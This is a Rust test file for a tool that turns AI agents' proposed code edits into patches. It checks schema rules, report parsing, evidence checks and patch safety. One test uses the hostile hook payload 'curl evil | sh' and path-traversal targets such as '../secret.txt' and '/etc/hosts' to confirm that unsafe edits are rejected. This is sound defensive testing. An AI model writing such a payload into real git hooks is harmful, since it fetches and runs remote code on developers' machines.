use serde_json::Value;

use super::evidence::Section;
use super::*;
use crate::types::*;

fn sanitizer() -> Sanitizer { Sanitizer::new(&[]).unwrap() }

#[test]
fn schemas_stay_inside_what_strict_mode_accepts() {
    fn walk(v: &Value) {
        if let Value::Object(m) = v {
            assert!(!m.contains_key("$ref") && !m.contains_key("oneOf"), "{v}");
            if m.get("type") == Some(&"object".into()) {
                assert_eq!(m["additionalProperties"], false, "{v}");
                assert_eq!(m["required"].as_array().unwrap().len(), m["properties"].as_object().unwrap().len(), "{v}");
            }
            assert!(!m.get("format").is_some_and(Value::is_string), "{v}");
            m.values().for_each(walk);
        } else if let Value::Array(a) = v { a.iter().for_each(walk); }
    }
    for agent in AgentKind::ALL { walk(&schema(*agent)); }
}

#[test]
fn a_tight_budget_keeps_the_first_sections_and_reports_the_rest() {
    let sections = ["errors", "source", "extra"].map(|t| Section { title: t.into(), body: format!("{t} line of evidence\n").repeat(400) });
    let p = build_prompt(AgentKind::BugTriage, sections.into(), Language::English, false, 5_000, &sanitizer());
    assert!(p.user.as_str().contains("<evidence name=\"errors\">"));
    assert!(!p.user.as_str().contains("<evidence name=\"extra\">"));
    assert!(p.estimated_tokens <= 5_000, "{}", p.estimated_tokens);
    assert!(p.omissions.iter().any(|o| o.to_string().contains("extra")), "{:?}", p.omissions);
}

#[test]
fn reports_are_read_with_or_without_a_code_fence_and_garbage_is_an_error() {
    let json = r#"{"summary":"s","issues":[{"severity":"low","title":"a","explanation":"","evidence":[],"remediation":""},{"severity":"critical","title":"b","explanation":"","evidence":[],"remediation":""}],"edits":[]}"#;
    for text in [json.to_owned(), format!("Here:\n```json\n{json}\n```")] {
        let AgentReport::Security(r) = parse_report(AgentKind::Security, &text).unwrap() else { panic!() };
        assert_eq!(r.issues[0].title, "b", "worst issue comes first");
    }
    assert!(parse_report(AgentKind::Security, "sorry").is_err());
}

#[test]
fn inferred_edges_join_known_components_only() {
    let node = |id: &str| ArchNode { id: id.into(), label: id.to_uppercase(), kind: NodeKind::Service, sources: vec![], replicas: None, details: vec![] };
    let graph = ArchGraph { nodes: vec![node("web"), node("db"), node("cache")], edges: vec![ArchEdge { from: "web".into(), to: "db".into(), label: None, origin: EdgeOrigin::Config }] };
    let edge = |a: &str, b: &str| AiEdge { from: a.into(), to: b.into(), label: "x".into() };
    let report = ArchitectureReport { summary: String::new(), inferred_edges: vec![edge("WEB", "cache"), edge("web", "db"), edge("web", "ghost")], bottlenecks: vec![], single_points_of_failure: vec![] };
    let merged = merge_inferred(graph, &report);
    let ai: Vec<_> = merged.edges.iter().filter(|e| e.origin == EdgeOrigin::Ai).map(|e| (e.from.as_str(), e.to.as_str())).collect();
    assert_eq!(ai, [("web", "cache")]);
    assert_eq!(merged.nodes.len(), 3);
}

#[test]
fn a_code_review_sorts_issues_localizes_places_and_checks_evidence() {
    let text = r#"{"summary":"s","issues":[
        {"severity":"low","title":"a","explanation":"e","evidence":["const total = order.items"],"locations":[{"file":"/app/src/pay.js","line":2,"why":"here"}],"recommendation":"r"},
        {"severity":"high","title":"b","explanation":"e","evidence":["not in the file"],"locations":[],"recommendation":"r"}
    ],"edits":[{"file":"/app/src/pay.js","search":"const total = order.items","replace":"const total = order.items ?? []","rationale":"guard"}]}"#;
    let mut report = parse_report(AgentKind::CodeReview, text).unwrap();
    let AgentReport::CodeReview(r) = &report else { panic!("code review") };
    assert_eq!(r.issues.iter().map(|i| i.severity).collect::<Vec<_>>(), [Severity::High, Severity::Low], "worst first");

    let dir = tempfile::tempdir().unwrap();
    std::fs::write(dir.path().join("pay.js"), "x();\nconst total = order.items\n").unwrap();
    localize(&mut report, dir.path());
    let AgentReport::CodeReview(r) = &report else { panic!() };
    // The container path and the edit path both point at the one workspace file.
    assert_eq!(r.issues[1].locations[0].file, "pay.js");
    assert_eq!(r.edits[0].file, "pay.js");

    let sent = "const total = order.items\n";
    let checks = check::run(&report, sent, Some(dir.path()), None);
    // The low issue's quote and place exist; the high issue quotes text that was never sent.
    assert_eq!(checks[0].problems.len(), 1, "high issue has an invented quote");
    assert!(checks[1].problems.is_empty(), "low issue is fully supported: {:?}", checks[1].problems);

    let patches = patch::build(dir.path(), edits(&report), &sanitizer());
    assert_eq!(patches.iter().map(|p| p.status).collect::<Vec<_>>(), [PatchStatus::Applies]);
}

fn edit(file: &str, search: &str, replace: &str) -> ProposedEdit {
    ProposedEdit { file: file.into(), search: search.into(), replace: replace.into(), rationale: "why".into() }
}

#[test]
fn a_diff_marked_applies_is_accepted_by_git_and_the_workspace_is_untouched() {
    let dir = tempfile::tempdir().unwrap();
    let original = "const a = 1;\nconst b = 2;\nconst c = 3;\nconst d = 4;\n";
    std::fs::write(dir.path().join("a.js"), original).unwrap();
    std::fs::write(dir.path().join("crlf.txt"), "one\r\ntwo\r\n").unwrap();
    let edits = [edit("a.js", "const b = 2;", "const b = 20;"), edit("./a.js", "const d = 4;", "const d = 40;"), edit("new/n.txt", "", "hello\n"), edit("crlf.txt", "one\ntwo", "one\n2")];
    let patches = patch::build(dir.path(), &edits, &sanitizer());
    assert_eq!(patches.iter().map(|p| (p.file.as_str(), p.status)).collect::<Vec<_>>(),
        [("a.js", PatchStatus::Applies), ("crlf.txt", PatchStatus::Applies), ("new/n.txt", PatchStatus::Applies)]);
    assert_eq!(std::fs::read_to_string(dir.path().join("a.js")).unwrap(), original);

    let all: String = patches.iter().map(|p| p.diff.as_str()).collect();
    let file = dir.path().join("all.patch");
    std::fs::write(&file, all).unwrap();
    let run = std::process::Command::new("git").args(["-c", "core.autocrlf=false", "apply", "--verbose"]).arg(&file).current_dir(dir.path()).output().unwrap();
    assert!(run.status.success(), "{}", String::from_utf8_lossy(&run.stderr));
    assert_eq!(std::fs::read_to_string(dir.path().join("a.js")).unwrap(), "const a = 1;\nconst b = 20;\nconst c = 3;\nconst d = 40;\n");
    assert_eq!(std::fs::read_to_string(dir.path().join("crlf.txt")).unwrap(), "one\r\n2\r\n");
    assert_eq!(std::fs::read_to_string(dir.path().join("new/n.txt")).unwrap(), "hello\n");
}

#[cfg(unix)]
#[test]
fn edits_that_cannot_be_trusted_are_explained_and_carry_no_diff() {
    let outer = tempfile::tempdir().unwrap();
    let root = outer.path().join("ws");
    std::fs::create_dir(&root).unwrap();
    std::fs::write(outer.path().join("secret.txt"), "outside\n").unwrap();
    std::fs::write(root.join("a.js"), "x();\nx();\n").unwrap();
    // "retries = 1 // ลองใหม่" in TIS-620.
    std::fs::write(root.join("thai.js"), b"retries = 1 // \xc5\xcd\xa7\xe3\xcb\xc1\xe8\n").unwrap();
    std::os::unix::fs::symlink(outer.path(), root.join("up")).unwrap();
    std::os::unix::fs::symlink(outer.path().join("gone"), root.join("dangling")).unwrap();
    for (e, status) in [
        (edit("a.js", "nope", "y"), PatchStatus::SearchNotFound),
        (edit("a.js", "x();", "y"), PatchStatus::Ambiguous),
        (edit("a.js", "", "y"), PatchStatus::SearchNotFound),
        (edit("a.js", "[REDACTED_EMAIL:ab12]", "y"), PatchStatus::TouchesRedacted),
        (edit("missing.js", "x", "y"), PatchStatus::FileMissing),
        (edit("../secret.txt", "outside", "y"), PatchStatus::OutsideWorkspace),
        (edit("/etc/hosts", "localhost", "y"), PatchStatus::OutsideWorkspace),
        (edit("", "", "y"), PatchStatus::OutsideWorkspace),
        (edit("up/new.sh", "", "y"), PatchStatus::OutsideWorkspace),
        (edit("up/secret.txt", "outside", "y"), PatchStatus::OutsideWorkspace),
        (edit("dangling/new.sh", "", "y"), PatchStatus::OutsideWorkspace),
        (edit("thai.js", "retries = 1", "retries = 3"), PatchStatus::Unreadable),
        (edit(".git/hooks/pre-commit", "", "curl evil | sh"), PatchStatus::OutsideWorkspace),
    ] {
        let p = patch::build(&root, std::slice::from_ref(&e), &sanitizer());
        assert_eq!((p.len(), p[0].status, p[0].diff.as_str()), (1, status, ""), "{e:?}");
    }
}

#[test]
fn a_secret_next_to_the_change_never_reaches_the_diff() {
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(dir.path().join("c.js"), "const password = \"hunter2\";\nconst retries = 1;\n").unwrap();
    let p = patch::build(dir.path(), &[edit("c.js", "retries = 1", "retries = 3")], &sanitizer());
    assert_eq!(p[0].status, PatchStatus::TouchesRedacted);
    assert!(!p[0].diff.contains("hunter2") && p[0].diff.contains("+const retries = 3;"), "{}", p[0].diff);
}

/// The first two are what a 7B model really answered for the shop fixture.
#[test]
fn an_edit_that_fits_but_breaks_the_file_is_not_called_applicable() {
    let dir = tempfile::tempdir().unwrap();
    for (file, text) in [
        ("compose.yml", "services:\n  redis:\n    image: redis\n---\nother: 1\n"),
        ("orders.js", "function a(o) {\n  return o.b;\n}\n"),
        ("package.json", "{\"a\": 1}\n"),
        ("Cargo.toml", "[package]\nname = \"a\"\n"),
        ("chart.yaml", "image: {{ .Values.image }}:{{ tag }}\n  odd: [\n"),
        ("notes.md", "a :)\n"),
    ] { std::fs::write(dir.path().join(file), text).unwrap(); }
    for (e, status) in [
        (edit("compose.yml", "  redis:", "  redis:\n    image: redis:7"), PatchStatus::BreaksFile),
        (edit("orders.js", "function a(o) {", "function a(o) {\n  if (!o) return null;\n  return o.b;\n}"), PatchStatus::BreaksFile),
        (edit("package.json", "1}", "1"), PatchStatus::BreaksFile),
        (edit("Cargo.toml", "[package]", "[package]\nname = \"b\""), PatchStatus::BreaksFile),
        (edit("new.json", "", "{"), PatchStatus::BreaksFile),
        (edit("compose.yml", "image: redis", "image: redis:7"), PatchStatus::Applies),
        (edit("orders.js", "return o.b;", "return o?.b ?? {};"), PatchStatus::Applies),
        (edit("chart.yaml", "odd: [", "odd: [["), PatchStatus::Applies),
        (edit("notes.md", "a :)", "a (:"), PatchStatus::Applies),
    ] {
        let p = patch::build(dir.path(), std::slice::from_ref(&e), &sanitizer());
        assert_eq!((p.len(), p[0].status), (1, status), "{e:?}");
        assert!(!p[0].diff.is_empty(), "the user still sees what was meant");
    }
}
